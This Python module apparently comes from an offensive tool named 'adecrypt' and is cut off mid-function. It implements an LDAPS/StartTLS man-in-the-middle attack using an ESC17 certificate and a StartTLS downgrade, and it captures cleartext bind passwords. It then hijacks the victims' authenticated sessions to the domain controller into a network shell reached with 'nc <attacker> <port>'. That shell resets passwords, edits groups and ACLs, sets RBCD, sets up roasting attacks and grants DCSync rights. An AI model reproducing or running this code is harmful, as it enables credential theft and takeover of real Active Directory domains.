# -*- coding: utf-8 -*-
"""LDAPS mode: LDAP-over-TLS MITM via ESC17 cert + cleartext bind capture.

Covers:
  - **636** (LDAPS, implicit TLS): immediate TLS termination (ESC17 cert);
  - **389 StartTLS**: we handle the StartTLS upgrade then terminate the TLS;
  - **--strip**: we refuse StartTLS (downgrade) to capture a cleartext bind.

Native ASN.1/BER parsing of the `bindRequest`:
  - **simple bind**  -> DN + cleartext password;
  - **SASL PLAIN**   -> authcid + cleartext password;
  - SASL Kerberos/NTLM/EXTERNAL -> flagged "not capturable".

The password is read from the client `bindRequest` (before any DC validation).
We then relay to the real DC so authentication succeeds (transparent).
"""
import queue
import shlex
import socket
import ssl
import sys
import threading
import time

from ..certs import CertStore, upstream_context
from ..logging_utils import cred, log
from ..net import (ARPSpoofer, NetRedirect, Shutdown,
                   exclude_targets, expand_targets)

SO_ORIGINAL_DST = 80
STARTTLS_OID = b"1.3.6.1.4.1.1466.20037"


# --------------------------------------------------------------------------- #
# ASN.1 / BER minimal
# --------------------------------------------------------------------------- #
def _read_tlv(data, i):
    """(tag, value, next_index) - raises IndexError if truncated."""
    tag = data[i]; i += 1
    b = data[i]; i += 1
    if b < 0x80:
        length = b
    else:
        n = b & 0x7F
        length = int.from_bytes(data[i:i + n], "big"); i += n
    value = data[i:i + length]; i += length
    return tag, value, i


def _len_enc(n):
    if n < 0x80:
        return bytes([n])
    body = n.to_bytes((n.bit_length() + 7) // 8, "big")
    return bytes([0x80 | len(body)]) + body


def _try_frame(buf):
    """Extracts a complete LDAPMessage (SEQUENCE) from the buffer. (msg, rest) or None."""
    if len(buf) < 2 or buf[0] != 0x30:
        return None
    b = buf[1]
    if b < 0x80:
        hdr, length = 2, b
    else:
        n = b & 0x7F
        if len(buf) < 2 + n:
            return None
        length = int.from_bytes(buf[2:2 + n], "big"); hdr = 2 + n
    end = hdr + length
    if len(buf) < end:
        return None
    return buf[:end], buf[end:]


def _iter_ldap(buf):
    msgs = []
    while True:
        framed = _try_frame(buf)
        if not framed:
            break
        msg, buf = framed
        msgs.append(msg)
    return msgs, buf


def parse_bind(msg):
    """None | ('simple', dn, pwd) | ('plain', user, pwd) | ('sasl', dn, mech)."""
    try:
        _, val, _ = _read_tlv(msg, 0)          # LDAPMessage SEQUENCE
        _, _mid, i = _read_tlv(val, 0)          # messageID INTEGER
        tag, op, _ = _read_tlv(val, i)          # protocolOp
        if tag != 0x60:                         # bindRequest [APPLICATION 0]
            return None
        _, _ver, j = _read_tlv(op, 0)           # version INTEGER
        _, name, j = _read_tlv(op, j)           # name LDAPDN
        dn = name.decode("utf-8", "replace")
        atag, aval, _ = _read_tlv(op, j)        # authentication CHOICE
        if atag == 0x80:                        # simple [0]
            return ("simple", dn, aval.decode("utf-8", "replace"))
        if atag == 0xA3:                        # sasl [3] SaslCredentials
            _, mech, k = _read_tlv(aval, 0)
            mech_s = mech.decode("utf-8", "replace")
            if mech_s.upper() == "PLAIN" and k < len(aval):
                _, creds, _ = _read_tlv(aval, k)
                parts = creds.split(b"\x00")    # authzid \0 authcid \0 passwd
                if len(parts) >= 3:
                    return ("plain", parts[1].decode("utf-8", "replace"),
                            parts[2].decode("utf-8", "replace"))
            inner = ""                          # real mechanism under GSS-SPNEGO
            if b"NTLMSSP\x00" in aval:
                inner = "NTLM"
            elif b"\x2a\x86\x48\x86\xf7\x12\x01\x02\x02" in aval:   # OID krb5 1.2.840.113554.1.2.2
                inner = "Kerberos"
            return ("sasl", dn, mech_s, inner)
    except Exception:
        return None
    return None


def _is_starttls(msg):
    return STARTTLS_OID in msg


def _result_code(msg):
    try:
        _, val, _ = _read_tlv(msg, 0)
        _, _mid, i = _read_tlv(val, 0)
        _, op, _ = _read_tlv(val, i)            # extendedResp [APPLICATION 24]
        t, rc, _ = _read_tlv(op, 0)             # resultCode ENUMERATED
        return int.from_bytes(rc, "big") if t == 0x0A else None
    except Exception:
        return None


def _ext_response(request_msg, result_code):
    """ExtendedResponse (reuses the request messageID) with the given resultCode."""
    _, val, _ = _read_tlv(request_msg, 0)
    _, _mid, i = _read_tlv(val, 0)
    mid_tlv = val[:i]                            # raw messageID TLV
    content = bytes([0x0A, 0x01, result_code]) + b"\x04\x00" + b"\x04\x00"
    ext = bytes([0x78]) + _len_enc(len(content)) + content
    body = mid_tlv + ext
    return bytes([0x30]) + _len_enc(len(body)) + body


def _starttls_fail(msg):
    return _ext_response(msg, 0x35)              # unwillingToPerform


def _starttls_success(msg):
    return _ext_response(msg, 0x00)              # success


def ntlm_message(msg):
    """Extracts the encapsulated NTLMSSP message (SASL/SPNEGO) from an LDAPMessage, else None."""
    idx = msg.find(b"NTLMSSP\x00")
    return msg[idx:] if idx >= 0 else None


# --------------------------------------------------------------------------- #
# Minimal BER encoding (shared: SPNEGO downgrade + LDAP shell)
# --------------------------------------------------------------------------- #
def _tlv(tag, val):
    return bytes([tag]) + _len_enc(len(val)) + val


def _ber_int(n):
    if n == 0:
        return _tlv(0x02, b"\x00")
    b = n.to_bytes((n.bit_length() + 7) // 8, "big")
    if b[0] & 0x80:
        b = b"\x00" + b
    return _tlv(0x02, b)


def ldap_msg_info(msg):
    """(messageID, protocolOp_tag, resultCode|None) of an LDAPMessage. The resultCode
    extraction is isolated: an op with empty content (unbindRequest [APP 2] NULL, abandon...)
    must NOT cause the optag to be lost, otherwise an unrecognized unbind would be relayed to
    the DC (which would close the connection)."""
    try:
        _, val, _ = _read_tlv(msg, 0)
        _, mid_b, i = _read_tlv(val, 0)
        mid = int.from_bytes(mid_b, "big")
        optag = val[i]
        rc = None
        try:                                            # resultCode best-effort (may be absent)
            _, opval, _ = _read_tlv(val, i)
            t, rcb, _ = _read_tlv(opval, 0)
            if t == 0x0A:
                rc = int.from_bytes(rcb, "big")
        except Exception:
            pass
        return mid, optag, rc
    except Exception:
        return None, None, None


# --------------------------------------------------------------------------- #
# Interactive LDAP shell over a seized session (bypasses the relay MIC wall)
# --------------------------------------------------------------------------- #
_RC = {0: "success", 1: "operationsError", 16: "noSuchAttribute",
       17: "undefinedAttributeType", 19: "constraintViolation",
       20: "attributeOrValueExists", 21: "invalidAttributeSyntax", 32: "noSuchObject",
       34: "invalidDNSyntax", 50: "insufficientAccessRights", 53: "unwillingToPerform",
       68: "entryAlreadyExists"}


def _u16pwd(pwd):
    """unicodePwd = password in double quotes, encoded UTF-16LE (write via LDAPS)."""
    return ('"' + pwd + '"').encode("utf-16-le")


# standard access masks for add_ace (values aligned with impacket dacledit)
_ACE_RIGHTS = {"genericall": 0x000F01FF, "genericwrite": 0x00020028,
               "writedacl": 0x00040000, "writeowner": 0x00080000, "self": 0x00000008}


class LdapShell:
    """MULTI-SESSION interactive LDAP shell on top of sessions that are **already
    authenticated** (unsealed).

    When a victim's credentialed bind succeeds in cleartext (LDAPS, CBT off), adecrypt *seizes*
    its connection to the DC and runs operations **AS the victim** (limited by its rights).
    We act on the existing connection -> **no MIC to recompute** (bypasses the NTLM->LDAP relay
    wall). A SINGLE console (nc <attacker> <port>) drives the POOL of seized sessions
    (REG registry): `sessions` lists them, `use <id>` picks the active one, and all other
    commands run on the ACTIVE session.
    """
    HELP = (
        "commands:\n"
        "  help\n"
        "  sessions                              list hijacked sessions (id/identity/source/age)\n"
        "  use <id>                              switch the ACTIVE session\n"
        "  whoami\n"
        "  search <baseDN|.> <filter> [attrs...] (. = domain NC ; filter ex: (sAMAccountName=x))\n"
        "  get <dn|sam> [attrs...]               read one object's attributes (base scope)\n"
        "  members <group DN|name>               list group members\n"
        "  memberof <user DN|sam>                list a user's groups\n"
        "  modify <dn|sam> <add|delete|replace> <attr> [value]\n"
        "  set_attr <dn|sam> <attr> <value>      (modify replace)\n"
        "  add_attr <dn|sam> <attr> <value>      (modify add)\n"
        "  del_attr <dn|sam> <attr> [value]      (modify delete)\n"
        "  add_user_to_group <user DN|sam> <group DN|name>\n"
        "  del_user_from_group <user DN|sam> <group DN|name>\n"
        "  add_computer <name> <password> [OU-DN]   (needs MachineAccountQuota>0)\n"
        "  del_computer <name>\n"
        "  add_object <DN> <objectClass[,oc2]> [attr=val ...]\n"
        "  del_object <dn|sam>\n"
        "  passwd <user DN|sam> <newpassword>       (reset unicodePwd via LDAPS)\n"
        "  disable <user> | enable <user>           (toggle ACCOUNTDISABLE)\n"
        "  asreproast <user> | nopreauth <user>     (set DONT_REQUIRE_PREAUTH)\n"
        "  set_spn <user> <spn>                     (targeted Kerberoast)\n"
        "  set_rbcd <target-sam> <attacker-sam>     (RBCD: attacker impersonates on target)\n"
        "  clear_rbcd <target-sam>                  (remove msDS-AllowedToActOnBehalf...)\n"
        "  add_ace <target-dn|sam> <sid|principal> <genericall|genericwrite|writedacl|writeowner|self>\n"
        "  set_owner <dn|sam> <sid|principal>       (set the SD owner)\n"
        "  grant_dcsync <sam>                       (grant replication rights; dump = secretsdump)\n"
        "  exit\n"
        "note: DNs accept a sAMAccountName (auto-resolved). Everything runs AS the ACTIVE\n"
        "      hijacked victim -> limited by ITS rights (privileged ops fail with resultCode=50)."
    )

    def __init__(self, port=11337):
        self.port = port
        self._started = False

    # --- attaching a seized session to the POOL --------------------------- #
    def attach(self, up, up_lock, domain, peer, identity=None):
        """Adds the seized session to the registry pool (creates a HijackedSession:
        reader + keepalive + muxed execute), claims it for dedup, and starts the console
        ONCE only (on the 1st seize). Never one port per session."""
        sid = REG.new_sid()
        sess = HijackedSession(sid, up, up_lock, domain, peer, identity)
        REG.add(sess)                        # pool + per-identity dedup (1 per account)
        log.warning("[HIJACK] session #%d seized : %s @ %s -> added to the shell pool "
                    "(connect: nc <attacker> %d ; 'sessions' to list, 'use <id>' to switch)",
                    sid, sess.identity, peer, self.port)
        if not self._started:
            self._started = True
            threading.Thread(target=self._serve, daemon=True).start()

    def _serve(self):
        srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.bind(("0.0.0.0", self.port))
        srv.listen(5)
        log.warning("[SHELL] multi-session LDAP shell on 0.0.0.0:%d  (connect: nc <attacker> %d ; "
                    "'sessions' lists targets, 'use <id>' switches)", self.port, self.port)
        while True:
            try:
                c, _ = srv.accept()
            except OSError:
                break
            threading.Thread(target=self._client, args=(c,), daemon=True).start()

    def _client(self, c):
        try:
            c.sendall(b"[adecrypt LDAP shell] multi-session. 'help' for commands, 'sessions' to "
                      b"list.\nAll ops run AS the ACTIVE hijacked victim (limited by ITS rights).\n")
            f = c.makefile("rb")
            while True:
                c.sendall(b"\nLDAP# ")
                line = f.readline()
                if not line:
                    break
                cmd = line.decode("utf-8", "replace").strip()
                if not cmd:
                    continue
                if cmd in ("exit", "quit"):
                    break
                try:
                    out = self._dispatch(cmd)
                except Exception as e:
                    out = "error: %s" % e
                c.sendall((out + "\n").encode("utf-8", "replace"))
        except Exception:
            pass
        finally:
            try:
                c.close()
            except Exception:
                pass

    # --- domain / DN -------------------------------------------------------- #
    def _nc(self):
        """NC of the ACTIVE session's domain. Already resolved at seize time (NTLM Type3
        domain or RootDSE) and stored on the HijackedSession; falls back to RootDSE if empty."""
        s = REG.active()
        if s is None:
            return ""
        if s.nc:
            return s.nc
        s.nc = self._rootdse_nc() or ""
        if s.nc:
            log.info("[SHELL] domain NC discovered via RootDSE: %s", s.nc)
        return s.nc

    def _rootdse_nc(self):
        """Reads defaultNamingContext from RootDSE (base '' scope base) on the seized session."""
        try:
            op = self._search_op("", "(objectClass=*)", ["defaultNamingContext"], scope=0)
            _, ents, _ = self._exec(op)
            if ents:
                v = self._entry_attr(ents[0], "defaultNamingContext")
                if v:
                    return v.decode("utf-8", "replace")
        except Exception:
            pass
        return None

    # --- sending an LDAPMessage on the ACTIVE session --------------------- #
    def _exec(self, op_ber, controls=b""):
        """Delegates to the registry's ACTIVE session: emits {messageID, op, controls?} and
        collects the muxed response. Returns (resultCode|None, [searchResEntry...], error)."""
        s = REG.active()
        if s is None:
            return None, [], "no active LDAP session yet (waiting for a victim bind)"
        return s.execute(op_ber, controls)

    # --- builders BER ------------------------------------------------------- #
    def _filter_ber(self, filt):
        f = filt.strip()
        if f.startswith("(") and f.endswith(")"):
            f = f[1:-1]
        if "=" in f:
            a, v = f.split("=", 1)
            if v == "*":
                return _tlv(0x87, a.encode())                        # present [7]
            return _tlv(0xA3, _tlv(0x04, a.encode()) + _tlv(0x04, v.encode()))  # equality [3]
        return _tlv(0x87, b"objectClass")

    def _search_op(self, base, filt, attrs, scope=2):
        return _tlv(0x63,
                    _tlv(0x04, base.encode()) + _tlv(0x0A, bytes([scope])) + _tlv(0x0A, bytes([0]))
                    + _ber_int(200) + _ber_int(0) + _tlv(0x01, b"\x00")
                    + self._filter_ber(filt)
                    + _tlv(0x30, b"".join(_tlv(0x04, a.encode()) for a in attrs)))

    def _modify_op(self, dn, modop, attr, values):
        vals = _tlv(0x31, b"".join(_tlv(0x04, v) for v in values))
        partial = _tlv(0x30, _tlv(0x04, attr.encode()) + vals)
        change = _tlv(0x30, _tlv(0x0A, bytes([modop])) + partial)
        return _tlv(0x66, _tlv(0x04, dn.encode()) + _tlv(0x30, change))

    def _add_op(self, dn, attrs):
        body = b"".join(
            _tlv(0x30, _tlv(0x04, name.encode()) + _tlv(0x31, b"".join(_tlv(0x04, v) for v in vals)))
            for name, vals in attrs)
        return _tlv(0x68, _tlv(0x04, dn.encode()) + _tlv(0x30, body))

    def _del_op(self, dn):
        return _tlv(0x4A, dn.encode())                   # delRequest [APPLICATION 10] (primitive)

    def _get_attr(self, dn, attr):
        """1st value (bytes) of an object's attribute (search base scope), or None."""
        _, ents, err = self._exec(self._search_op(dn, "(objectClass=*)", [attr], scope=0))
        if err or not ents:
            return None
        return self._entry_attr(ents[0], attr)

    # --- name -> DN resolution, SID/GUID/ACE (RBCD, DCSync) ---------------- #
    _OWNER = bytes.fromhex("01020000000000052000000020020000")   # S-1-5-32-544 (BUILTIN\Admins)

    def _resolve(self, name):
        """Accepts a DN (contains '=') as-is, otherwise resolves a sAMAccountName -> DN."""
        if "=" in name:
            return name
        for filt in ("(sAMAccountName=%s)" % name, "(sAMAccountName=%s$)" % name):
            _, ents, _ = self._exec(self._search_op(self._nc(), filt, ["distinguishedName"]))
            if ents:
                return self._entry_dn(ents[0])
        return None

    @staticmethod
    def _sd_control(flags=4):
        inner = _tlv(0x30, _ber_int(flags))                      # SEQUENCE { INTEGER }
        ctrl = _tlv(0x30, _tlv(0x04, b"1.2.840.113556.1.4.801")
                    + _tlv(0x01, b"\xff") + _tlv(0x04, inner))    # {OID, criticality, value}
        return _tlv(0xA0, ctrl)                                  # controls [0]

    @staticmethod
    def _entry_dn(m):
        _, val, _ = _read_tlv(m, 0)
        _, _mid, i = _read_tlv(val, 0)
        _, opv, _ = _read_tlv(val, i)
        _, name, _ = _read_tlv(opv, 0)
        return name.decode("utf-8", "replace")

    @staticmethod
    def _entry_attr(m, want):
        """RAW value (bytes) of the 1st attribute named `want` (case-insensitive)."""
        try:
            _, val, _ = _read_tlv(m, 0)
            _, _mid, i = _read_tlv(val, 0)
            _, opv, _ = _read_tlv(val, i)
            _, _name, j = _read_tlv(opv, 0)
            _, attrs, _ = _read_tlv(opv, j)
            k = 0
            while k < len(attrs):
                _, pa, k = _read_tlv(attrs, k)
                _, atype, p = _read_tlv(pa, 0)
                if atype.decode("utf-8", "replace").lower() == want.lower():
                    _, vset, _ = _read_tlv(pa, p)
                    _, one, _ = _read_tlv(vset, 0)
                    return one
        except Exception:
            pass
        return None

    @staticmethod
    def _entry_attr_all(m, want):
        """ALL values (bytes) of the multi-valued attribute `want` of a searchResEntry."""
        out = []
        try:
            _, val, _ = _read_tlv(m, 0)
            _, _mid, i = _read_tlv(val, 0)
            _, opv, _ = _read_tlv(val, i)
            _, _name, j = _read_tlv(opv, 0)
            _, attrs, _ = _read_tlv(opv, j)
            k = 0
            while k < len(attrs):
                _, pa, k = _read_tlv(attrs, k)
                _, atype, p = _read_tlv(pa, 0)
                if atype.decode("utf-8", "replace").lower() == want.lower():
                    _, vset, _ = _read_tlv(pa, p)
                    q = 0
                    while q < len(vset):
                        _, one, q = _read_tlv(vset, q)
                        out.append(one)
        except Exception:
            pass
        return out

    @staticmethod
    def _rbcd_sd(sid):
        """SD for msDS-AllowedToActOnBehalfOfOtherIdentity: DACL with 1 ACE allow full -> sid."""
        body = (0x000F01FF).to_bytes(4, "little") + sid
        ace = bytes([0x00, 0x00]) + (4 + len(body)).to_bytes(2, "little") + body
        dacl = (bytes([0x02, 0x00]) + (8 + len(ace)).to_bytes(2, "little")
                + (1).to_bytes(2, "little") + b"\x00\x00" + ace)
        hdr = (bytes([0x01, 0x00]) + (0x8004).to_bytes(2, "little")
               + (20 + len(dacl)).to_bytes(4, "little") + b"\x00\x00\x00\x00"
               + b"\x00\x00\x00\x00" + (20).to_bytes(4, "little"))
        return hdr + dacl + LdapShell._OWNER

    @staticmethod
    def _obj_ace(sid, guid_le, mask=0x00000100):
        """ACCESS_ALLOWED_OBJECT_ACE (extended right on ObjectType=guid) -> sid."""
        body = mask.to_bytes(4, "little") + (1).to_bytes(4, "little") + guid_le + sid
        return bytes([0x05, 0x00]) + (4 + len(body)).to_bytes(2, "little") + body

    @staticmethod
    def _sd_add_aces(sd, aces):
        """Adds ACEs to the DACL of a self-relative SD, reassembles (dacl,sacl,owner,group)."""
        ctrl = sd[2:4]
        oo, go = int.from_bytes(sd[4:8], "little"), int.from_bytes(sd[8:12], "little")
        so, do = int.from_bytes(sd[12:16], "little"), int.from_bytes(sd[16:20], "little")
        if not do:
            raise ValueError("SD without DACL")
        sid_blob = (lambda o: sd[o:o + 8 + 4 * sd[o + 1]] if o else b"")
        acl_blob = (lambda o: sd[o:o + int.from_bytes(sd[o + 2:o + 4], "little")] if o else b"")
        owner, group, sacl, dacl = sid_blob(oo), sid_blob(go), acl_blob(so), acl_blob(do)
        rev = dacl[0]
        count = int.from_bytes(dacl[4:6], "little")
        body = dacl[8:int.from_bytes(dacl[2:4], "little")] + b"".join(aces)
        new_dacl = (bytes([rev, 0]) + (8 + len(body)).to_bytes(2, "little")
                    + (count + len(aces)).to_bytes(2, "little") + b"\x00\x00" + body)
        parts, pos, off = b"", 20, {}
        for key, blob in (("d", new_dacl), ("s", sacl), ("o", owner), ("g", group)):
            off[key] = pos if blob else 0
            parts += blob
            pos += len(blob)
        hdr = (bytes([0x01, 0x00]) + ctrl + off["o"].to_bytes(4, "little")
               + off["g"].to_bytes(4, "little") + off["s"].to_bytes(4, "little")
               + off["d"].to_bytes(4, "little"))
        return hdr + parts

    @staticmethod
    def _allow_ace(sid, mask):
        """ACCESS_ALLOWED_ACE (generic right via an access mask) -> sid."""
        body = mask.to_bytes(4, "little") + sid
        return bytes([0x00, 0x00]) + (4 + len(body)).to_bytes(2, "little") + body

    @staticmethod
    def _sd_set_owner(sd, owner_sid):
        """Replaces the Owner of a self-relative SD (DACL/SACL/group preserved), reassembles."""
        ctrl = sd[2:4]
        go = int.from_bytes(sd[8:12], "little")
        so = int.from_bytes(sd[12:16], "little")
        do = int.from_bytes(sd[16:20], "little")
        sid_blob = (lambda o: sd[o:o + 8 + 4 * sd[o + 1]] if o else b"")
        acl_blob = (lambda o: sd[o:o + int.from_bytes(sd[o + 2:o + 4], "little")] if o else b"")
        group, sacl, dacl, owner = sid_blob(go), acl_blob(so), acl_blob(do), owner_sid
        parts, pos, off = b"", 20, {}
        for key, blob in (("d", dacl), ("s", sacl), ("o", owner), ("g", group)):
            off[key] = pos if blob else 0
            parts += blob
            pos += len(blob)
        hdr = (bytes([0x01, 0x00]) + ctrl + off["o"].to_bytes(4, "little")
               + off["g"].to_bytes(4, "little") + off["s"].to_bytes(4, "little")
               + off["d"].to_bytes(4, "little"))
        return hdr + parts

    @staticmethod
    def _sid_to_bytes(s):
        """'S-1-5-21-a-b-c-rid' -> binary SID (revision, subauth count, authority, sub-authorities)."""
        p = s.split("-")
        rev, auth, subs = int(p[1]), int(p[2]), [int(x) for x in p[3:]]
        return (bytes([rev, len(subs)]) + auth.to_bytes(6, "big")
                + b"".join(x.to_bytes(4, "little") for x in subs))

    def _resolve_sid(self, token):
        """Binary SID from an 'S-1-...' string or a sAMAccountName (resolves objectSid)."""
        if token.upper().startswith("S-1-"):
            try:
                return self._sid_to_bytes(token)
            except Exception:
                return None
        for filt in ("(sAMAccountName=%s)" % token, "(sAMAccountName=%s$)" % token):
            _, ents, _ = self._exec(self._search_op(self._nc(), filt, ["objectSid"]))
            if ents:
                return self._entry_attr(ents[0], "objectSid")
        return None

    def _uac(self, name, bit, on, label):
        """Reads userAccountControl of `name`, sets/clears `bit`, rewrites (modify replace)."""
        dn = self._resolve(name)
        if not dn:
            return "user %r not found" % name
        cur = self._get_attr(dn, "userAccountControl")
        if cur is None:
            return "could not read userAccountControl of %s (rights?)" % dn
        try:
            val = int(cur.decode("utf-8", "replace"))
        except Exception:
            return "unexpected userAccountControl value on %s" % dn
        newval = (val | bit) if on else (val & ~bit)
        rc, _, err = self._exec(self._modify_op(dn, 2, "userAccountControl", [str(newval).encode()]))
        return err or ("%s %s: userAccountControl 0x%x -> 0x%x -> resultCode=%s"
                       % (label, dn, val, newval, self._rc(rc)))

    # --- formatting --------------------------------------------------------- #
    @staticmethod
    def _rc(rc):
        return "%s (%s)" % (rc, _RC.get(rc, "?"))

    @staticmethod
    def _fmt_entry(m):
        try:
            _, val, _ = _read_tlv(m, 0)
            _, _mid, i = _read_tlv(val, 0)
            _, opv, _ = _read_tlv(val, i)
            _, name, j = _read_tlv(opv, 0)
            lines = ["  " + name.decode("utf-8", "replace")]
            try:
                _, attrs, _ = _read_tlv(opv, j)
                k = 0
                while k < len(attrs):
                    _, pa, k = _read_tlv(attrs, k)
                    _, atype, p = _read_tlv(pa, 0)
                    _, vset, _ = _read_tlv(pa, p)
                    vv, q = [], 0
                    while q < len(vset):
                        _, one, q = _read_tlv(vset, q)
                        try:
                            vv.append(one.decode("utf-8"))
                        except Exception:
                            vv.append(one.hex())
                    lines.append("      %s: %s" % (atype.decode("utf-8", "replace"),
                                                   ", ".join(vv)))
            except Exception:
                pass
            return "\n".join(lines)
        except Exception:
            return "  <entry parse error>"

    # --- command dispatch -------------------------------------------------- #
    def _dispatch(self, cmd):
        try:
            parts = shlex.split(cmd)
        except ValueError:
            parts = cmd.split()
        c = parts[0].lower()
        a = parts[1:]
        if c == "help":
            return self.HELP
        if c in ("sessions", "list", "ls"):
            rows = REG.snapshot()
            if not rows:
                return "no hijacked session yet"
            out = ["   ID  IDENTITY                              SOURCE            AGE       STATE"]
            for sid, ident, peer, age, alive, active in rows:
                out.append(" %s #%-3d %-37s %-16s %3dm%02ds   %s" % (
                    "*" if active else " ", sid, (ident or "")[:37], peer,
                    age // 60, age % 60, "alive" if alive else "dead"))
            out.append("(* = active session ; 'use <id>' to switch)")
            return "\n".join(out)
        if c == "use":
            if len(a) < 1 or not a[0].isdigit():
                return "usage: use <id>"
            return ("active session -> #%s" % a[0] if REG.set_active(int(a[0]))
                    else "no such live session")
        if c == "whoami":
            rc, _, err = self._exec(_tlv(0x77, _tlv(0x80, b"1.3.6.1.4.1.4203.1.11.3")))
            return err or ("whoami: resultCode=%s (AD often returns an empty identity; "
                           "use 'search' as proof)" % self._rc(rc))
        if c == "search":
            base = self._nc() if (not a or a[0] == ".") else a[0]
            filt = a[1] if len(a) > 1 else "(objectClass=*)"
            attrs = a[2:] or ["distinguishedName", "sAMAccountName", "objectSid"]
            rc, entries, err = self._exec(self._search_op(base, filt, attrs))
            if err:
                return err
            head = "%d entr%s (resultCode=%s):" % (len(entries),
                                                   "y" if len(entries) == 1 else "ies",
                                                   self._rc(rc))
            return "\n".join([head] + [self._fmt_entry(m) for m in entries])
        if c == "get":
            if not a:
                return "usage: get <dn|sam> [attrs...]"
            dn = self._resolve(a[0])
            if not dn:
                return "%r not found" % a[0]
            rc, ents, err = self._exec(self._search_op(dn, "(objectClass=*)", a[1:], scope=0))
            if err:
                return err
            return "\n".join(["resultCode=%s:" % self._rc(rc)] + [self._fmt_entry(m) for m in ents])
        if c in ("members", "memberof"):
            if not a:
                return "usage: %s <name|DN>" % c
            dn = self._resolve(a[0])
            if not dn:
                return "%r not found" % a[0]
            attr = "member" if c == "members" else "memberOf"
            _, ents, err = self._exec(self._search_op(dn, "(objectClass=*)", [attr], scope=0))
            if err:
                return err
            vals = self._entry_attr_all(ents[0], attr) if ents else []
            head = "%d %s:" % (len(vals), attr)
            return "\n".join([head] + ["  " + v.decode("utf-8", "replace") for v in vals])
        if c in ("set_attr", "add_attr", "del_attr"):
            if len(a) < 2:
                return "usage: %s <DN|sam> <attr> [value]" % c
            modop = {"add_attr": 0, "del_attr": 1, "set_attr": 2}[c]
            dn = self._resolve(a[0])
            if not dn:
                return "target %r not found" % a[0]
            values = [a[2].encode()] if len(a) > 2 else []
            rc, _, err = self._exec(self._modify_op(dn, modop, a[1], values))
            return err or ("modify %s on %s -> resultCode=%s" % (c, dn, self._rc(rc)))
        if c == "modify":
            if len(a) < 3:
                return "usage: modify <dn|sam> <add|delete|replace> <attr> [value]"
            modop = {"add": 0, "delete": 1, "replace": 2}.get(a[1].lower())
            if modop is None:
                return "op must be add|delete|replace"
            dn = self._resolve(a[0])
            if not dn:
                return "target %r not found" % a[0]
            values = [a[3].encode()] if len(a) > 3 else []
            rc, _, err = self._exec(self._modify_op(dn, modop, a[2], values))
            return err or ("modify %s %s on %s -> resultCode=%s"
                           % (a[1].lower(), a[2], dn, self._rc(rc)))
        if c == "add_user_to_group":
            if len(a) < 2:
                return "usage: add_user_to_group <user DN|sam> <group DN|name>"
            udn, gdn = self._resolve(a[0]), self._resolve(a[1])
            if not udn or not gdn:
                return "user or group not found"
            rc, _, err = self._exec(self._modify_op(gdn, 0, "member", [udn.encode()]))
            return err or ("add %s to %s -> resultCode=%s" % (udn, gdn, self._rc(rc)))
        if c == "del_user_from_group":
            if len(a) < 2:
                return "usage: del_user_from_group <user DN|sam> <group DN|name>"
            udn, gdn = self._resolve(a[0]), self._resolve(a[1])
            if not udn or not gdn:
                return "user or group not found"
            rc, _, err = self._exec(self._modify_op(gdn, 1, "member", [udn.encode()]))
            return err or ("del %s from %s -> resultCode=%s" % (udn, gdn, self._rc(rc)))
        if c == "passwd":
            if len(a) < 2:
                return "usage: passwd <user DN|sam> <newpassword>"
            dn = self._resolve(a[0])
            if not dn:
                return "user %r not found" % a[0]
            rc, _, err = self._exec(self._modify_op(dn, 2, "unicodePwd", [_u16pwd(a[1])]))
            return err or ("password reset on %s -> resultCode=%s" % (dn, self._rc(rc)))
        if c == "add_computer":
            if len(a) < 2:
                return "usage: add_computer <name> <password> [containerDN]"
            name = a[0].rstrip("$")
            cont = a[2] if len(a) > 2 else ("CN=Computers," + self._nc())
            dn = "CN=%s,%s" % (name, cont)
            attrs = [                                    # minimal add (no dnsHostName/SPN
                ("objectClass", [b"top", b"person", b"organizationalPerson",   # -> avoids
                                 b"user", b"computer"]),                        # validation 53)
                ("sAMAccountName", [(name + "$").encode()]),
                ("userAccountControl", [b"4096"]),       # WORKSTATION_TRUST_ACCOUNT
                ("unicodePwd", [_u16pwd(a[1])]),
            ]
            rc, _, err = self._exec(self._add_op(dn, attrs))
            hint = ("  (resultCode=53 -> MachineAccountQuota=0 ? create it as a privileged "
                    "victim, or use an existing account you control)" if rc == 53 else "")
            return err or ("add_computer '%s$' -> resultCode=%s  (DN=%s)%s"
                           % (name, self._rc(rc), dn, hint))
        if c == "del_computer":
            if not a:
                return "usage: del_computer <name>"
            name = a[0].rstrip("$")
            dn = self._resolve(name + "$") or self._resolve(name)
            if not dn:
                return "computer %s$ not found" % name
            rc, _, err = self._exec(self._del_op(dn))
            return err or ("del_computer %s$ -> resultCode=%s  (DN=%s)" % (name, self._rc(rc), dn))
        if c == "add_object":
            if len(a) < 2:
                return "usage: add_object <DN> <objectClass[,oc2]> [attr=val ...]"
            attrs = [("objectClass", [oc.encode() for oc in a[1].split(",") if oc])]
            extra = {}
            for kv in a[2:]:
                if "=" not in kv:
                    return "bad attr spec %r (expected attr=val)" % kv
                k2, v2 = kv.split("=", 1)
                extra.setdefault(k2, []).append(v2.encode())
            attrs += list(extra.items())
            rc, _, err = self._exec(self._add_op(a[0], attrs))
            return err or ("add_object %s -> resultCode=%s" % (a[0], self._rc(rc)))
        if c == "del_object":
            if not a:
                return "usage: del_object <DN|sam>"
            dn = self._resolve(a[0])
            if not dn:
                return "%r not found" % a[0]
            rc, _, err = self._exec(self._del_op(dn))
            return err or ("del_object %s -> resultCode=%s" % (dn, self._rc(rc)))
        if c == "set_rbcd":
            if len(a) < 2:
                return "usage: set_rbcd <target-sam> <attacker-sam>   (target = host to abuse)"
            tsam, asam = a[0].rstrip("$"), a[1].rstrip("$")
            tdn = self._resolve(tsam + "$") or self._resolve(tsam)
            if not tdn:
                return "target %s$ not found" % tsam
            _, e2, err = self._exec(self._search_op(
                self._nc(), "(sAMAccountName=%s$)" % asam, ["objectSid"]))
            if err:
                return err
            sid = self._entry_attr(e2[0], "objectSid") if e2 else None
            if not sid:
                return "could not read objectSid of %s$" % asam
            rc, _, err = self._exec(self._modify_op(
                tdn, 2, "msDS-AllowedToActOnBehalfOfOtherIdentity", [self._rbcd_sd(sid)]))
            return err or ("set_rbcd: %s$ can now impersonate any user on %s$ -> resultCode=%s "
                           "(target=%s)" % (asam, tsam, self._rc(rc), tdn))
        if c == "clear_rbcd":
            if not a:
                return "usage: clear_rbcd <target-sam|DN>"
            tdn = self._resolve(a[0].rstrip("$") + "$") or self._resolve(a[0])
            if not tdn:
                return "target %r not found" % a[0]
            rc, _, err = self._exec(self._modify_op(
